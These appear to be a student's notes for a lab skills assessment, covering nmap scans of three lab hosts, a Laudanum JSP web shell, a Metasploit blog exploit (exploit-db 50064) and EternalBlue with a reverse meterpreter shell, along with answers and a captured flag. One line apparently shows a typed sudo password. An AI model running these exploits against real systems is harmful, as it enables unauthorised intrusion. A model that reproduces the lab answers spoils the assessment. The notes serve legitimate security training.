# Host-1
#### ` What is the hostname of Host-1? (Format: all lower case)`

`shells-winsvr`

```shell
sudo nmap -sC -sV -O 172.16.1.11 
Starting Nmap 7.92 ( https://nmap.org ) at 2025-08-14 04:33 EDT
Nmap scan report for status.inlanefreight.local (172.16.1.11)
Host is up (0.0012s latency).
Not shown: 989 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-title: Inlanefreight Server Status
|_http-server-header: Microsoft-IIS/10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds  Windows Server 2019 Standard 17763 microsoft-ds
515/tcp  open  printer       Microsoft lpd
1801/tcp open  msmq?
2103/tcp open  msrpc         Microsoft Windows RPC
2105/tcp open  msrpc         Microsoft Windows RPC
2107/tcp open  msrpc         Microsoft Windows RPC
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: SHELLS-WINSVR
|   NetBIOS_Domain_Name: SHELLS-WINSVR
|   NetBIOS_Computer_Name: SHELLS-WINSVR
|   DNS_Domain_Name: shells-winsvr
|   DNS_Computer_Name: shells-winsvr
|   Product_Version: 10.0.17763
|_  System_Time: 2025-08-14T08:34:53+00:00
| ssl-cert: Subject: commonName=shells-winsvr
| Not valid before: 2025-08-13T08:20:37
|_Not valid after:  2026-02-12T08:20:37
|_ssl-date: 2025-08-14T08:34:58+00:00; 0s from scanner time.
8080/tcp open  http          Apache Tomcat 10.0.11
|_http-favicon: Apache Tomcat
|_http-title: Apache Tomcat/10.0.11
|_http-open-proxy: Proxy might be redirecting requests
MAC Address: 00:50:56:94:48:2F (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.92%E=4%D=8/14%OT=80%CT=1%CU=33305%PV=Y%DS=1%DC=D%G=Y%M=005056%T
OS:M=689D9FB2%P=x86_64-pc-linux-gnu)SEQ(SP=102%GCD=1%ISR=100%TI=I%CI=I%II=I
OS:%SS=S%TS=U)OPS(O1=M5B4NW8NNS%O2=M5B4NW8NNS%O3=M5B4NW8%O4=M5B4NW8NNS%O5=M
OS:5B4NW8NNS%O6=M5B4NNS)WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FF70
OS:)ECN(R=Y%DF=Y%T=80%W=FFFF%O=M5B4NW8NNS%CC=Y%Q=)T1(R=Y%DF=Y%T=80%S=O%A=S+
OS:%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=80%W=0%S=A%A=O%F=R%O=%RD=0%Q=)
OS:T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=80%W=0%S=A%A
OS:=O%F=R%O=%RD=0%Q=)T7(R=N)U1(R=Y%DF=N%T=80%IPL=164%UN=0%RIPL=G%RID=G%RIPC
OS:K=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=80%CD=Z)

Network Distance: 1 hop
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-time: 
|   date: 2025-08-14T08:34:52
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
|_nbstat: NetBIOS name: SHELLS-WINSVR, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:94:48:2f (VMware)
| smb-os-discovery: 
|   OS: Windows Server 2019 Standard 17763 (Windows Server 2019 Standard 6.3)
|   Computer name: shells-winsvr
|   NetBIOS computer name: SHELLS-WINSVR\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2025-08-14T01:34:52-07:00
|_clock-skew: mean: 1h23m59s, deviation: 3h07m49s, median: 0s

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 71.87 seconds
```
#### ` Exploit the target and gain a shell session. Submit the name of the folder located in C:\Shares\ (Format: all lower case)`

used the laudanum

```shell
┌─[htb-student@skills-foothold]─[~/172.16.1.12]
└──╼ $locate jsp/cmd
/usr/share/laudanum/jsp/cmd.war
```



```
cmd /c dir C:\Shares\
```

![[remmina_10.129.204.126_10.129.204.126_20250814-100323.png]]

# Host-2

![[remmina_10.129.202.232_10.129.202.232_20250814-104502.png]]

#### ` What distribution of Linux is running on Host-2? (Format: distro name, all lower case)`

```shell
sudo nmap -sC -sV -O 172.16.1.12
[sudo] password for htb-student: 
Sorry, try again.
[sudo] password for htb-student: 
Starting Nmap 7.92 ( https://nmap.org ) at 2025-08-14 06:11 EDT
Nmap scan report for blog.inlanefreight.local (172.16.1.12)
Host is up (0.0038s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 f6:21:98:29:95:4c:a4:c2:21:7e:0e:a4:70:10:8e:25 (RSA)
|   256 6c:c2:2c:1d:16:c2:97:04:d5:57:0b:1e:b7:56:82:af (ECDSA)
|_  256 2f:8a:a4:79:21:1a:11:df:ec:28:68:c2:ff:99:2b:9a (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-robots.txt: 1 disallowed entry 
|_/
|_http-title: Inlanefreight Gabber
|_http-server-header: Apache/2.4.41 (Ubuntu)
MAC Address: 00:50:56:94:E6:4A (VMware)
Device type: general purpose
Running: Linux 5.X
OS CPE: cpe:/o:linux:linux_kernel:5
OS details: Linux 5.0 - 5.4
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.84 seconds

```

#### `What language is the shell written in that gets uploaded when using the 50064.rb exploit?`

`php`

#### `Exploit the blog site and establish a shell session with the target OS. Submit the contents of /customscripts/flag.txt`

```shell
┌─[htb-student@skills-foothold]─[~/172.16.1.12]
└──╼ $searchsploit 50064
---------------------------------------------- ---------------------------------
 Exploit Title                                |  Path
---------------------------------------------- ---------------------------------
Lightweight facebook-styled blog 1.3 - Remote | php/webapps/50064.rb
---------------------------------------------- ---------------------------------
Shellcodes: No Results

┌─[htb-student@skills-foothold]─[~/172.16.1.12]
└──╼ $locate php/webapps/50064.rb
/usr/share/exploitdb/exploits/php/webapps/50064.rb


```

I needed to copy the explotdb file to metasploit modules

```shell
┌─[htb-student@skills-foothold]─[~/172.16.1.12]
└──╼ $sudo cp /usr/share/exploitdb/exploits/php/webapps/50064.rb /usr/share/metasploit-framework/modules/exploits/unix/webapp/

```

```shell
msf6 exploit(50064) > options

Module options (exploit/50064):

   Name       Current Setting       Required  Description
   ----       ---------------       --------  -----------
   PASSWORD   admin123!@#           yes       Blog password
   Proxies                          no        A proxy chain of format type:hos
                                              t:port[,type:host:port][...]
   RHOSTS     172.16.1.12           yes       The target host(s), range CIDR i
                                              dentifier, or hosts file with sy
                                              ntax 'file:<path>'
   RPORT      80                    yes       The target port (TCP)
   SSL        false                 no        Negotiate SSL/TLS for outgoing c
                                              onnections
   TARGETURI  /                     yes       The URI of the arkei gate
   USERNAME   admin                 yes       Blog username
   VHOST      blog.inlanefreight.l  no        HTTP server virtual host
              ocal


Payload options (php/meterpreter/bind_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LPORT  4444             yes       The listen port
   RHOST  172.16.1.12      no        The target address


Exploit target:

   Id  Name
   --  ----
   0   PHP payload


msf6 exploit(50064) > 

```


# Host -3

#### `What is the hostname of Host-3?`

`SHELLS-WINBLUE`

```shell
┌─[htb-student@skills-foothold]─[~]
└──╼ $sudo nmap -sC -sV -O 172.16.1.13
[sudo] password for htb-student: 
HTB_@cademy_stdnt!Sorry, try again.
[sudo] password for htb-student: 
Sorry, try again.
[sudo] password for htb-student: 
Starting Nmap 7.92 ( https://nmap.org ) at 2025-08-14 07:45 EDT
Nmap scan report for 172.16.1.13
Host is up (0.0018s latency).
Not shown: 996 closed tcp ports (reset)
PORT    STATE SERVICE      VERSION
80/tcp  open  http         Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: 172.16.1.13 - /
| http-methods: 
|_  Potentially risky methods: TRACE
135/tcp open  msrpc        Microsoft Windows RPC
139/tcp open  netbios-ssn  Microsoft Windows netbios-ssn
445/tcp open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds
MAC Address: 00:50:56:94:23:7C (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.92%E=4%D=8/14%OT=80%CT=1%CU=40257%PV=Y%DS=1%DC=D%G=Y%M=005056%T
OS:M=689DCC8F%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=108%TI=I%CI=I%II=I
OS:%SS=S%TS=A)OPS(O1=M5B4NW8ST11%O2=M5B4NW8ST11%O3=M5B4NW8NNT11%O4=M5B4NW8S
OS:T11%O5=M5B4NW8ST11%O6=M5B4ST11)WIN(W1=2000%W2=2000%W3=2000%W4=2000%W5=20
OS:00%W6=2000)ECN(R=Y%DF=Y%T=80%W=2000%O=M5B4NW8NNS%CC=Y%Q=)T1(R=Y%DF=Y%T=8
OS:0%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=80%W=0%S=A%A=O%F=R%O
OS:=%RD=0%Q=)T5(R=Y%DF=Y%T=80%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=80
OS:%W=0%S=A%A=O%F=R%O=%RD=0%Q=)T7(R=N)U1(R=Y%DF=N%T=80%IPL=164%UN=0%RIPL=G%
OS:RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=80%CD=Z)

Network Distance: 1 hop
Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 2h19m59s, deviation: 4h02m29s, median: 0s
|_nbstat: NetBIOS name: SHELLS-WINBLUE, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:94:23:7c (VMware)
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: SHELLS-WINBLUE
|   NetBIOS computer name: SHELLS-WINBLUE\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2025-08-14T04:46:18-07:00
| smb-security-mode: 
|   account_used: <blank>
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2025-08-14T11:46:18
|_  start_date: 2025-08-14T10:22:35

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 41.20 seconds

```

#### `Exploit and gain a shell session with Host-3. Then submit the contents of C:\Users\Administrator\Desktop\Skills-flag.txt`

```shell
Module options (exploit/windows/smb/ms17_010_psexec):

   Name               Current Setting    Required  Description
   ----               ---------------    --------  -----------
   DBGTRACE           false              yes       Show extra debug trace info
   LEAKATTEMPTS       99                 yes       How many times to try to le
                                                   ak transaction
   NAMEDPIPE                             no        A named pipe that can be co
                                                   nnected to (leave blank for
                                                    auto)
   NAMED_PIPES        /usr/share/metasp  yes       List of named pipes to chec
                      loit-framework/da            k
                      ta/wordlists/name
                      d_pipes.txt
   RHOSTS             172.16.1.13        yes       The target host(s), range C
                                                   IDR identifier, or hosts fi
                                                   le with syntax 'file:<path>
                                                   '
   RPORT              445                yes       The Target port (TCP)
   SERVICE_DESCRIPTI                     no        Service description to to b
   ON                                              e used on target for pretty
                                                    listing
   SERVICE_DISPLAY_N                     no        The service display name
   AME
   SERVICE_NAME                          no        The service name
   SHARE              ADMIN$             yes       The share to connect to, ca
                                                   n be an admin share (ADMIN$
                                                   ,C$,...) or a normal read/w
                                                   rite folder share
   SMBDomain          .                  no        The Windows domain to use f
                                                   or authentication
   SMBPass                               no        The password for the specif
                                                   ied username
   SMBUser                               no        The username to authenticat
                                                   e as


Payload options (windows/meterpreter/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thr
                                        ead, process, none)
   LHOST     172.16.1.5       yes       The listen address (an interface may b
                                        e specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic


```
used eternal blue 

```shell


meterpreter > ls
Listing: C:\Users\Administrator\Desktop
=======================================

Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100666/rw-rw-rw-  14    fil   2021-10-18 15:26:10 -0400  Skills-flag.txt
100666/rw-rw-rw-  282   fil   2020-10-05 19:18:25 -0400  desktop.ini

meterpreter > cat Skills-flag.txt 
One-H0st-Down!
```
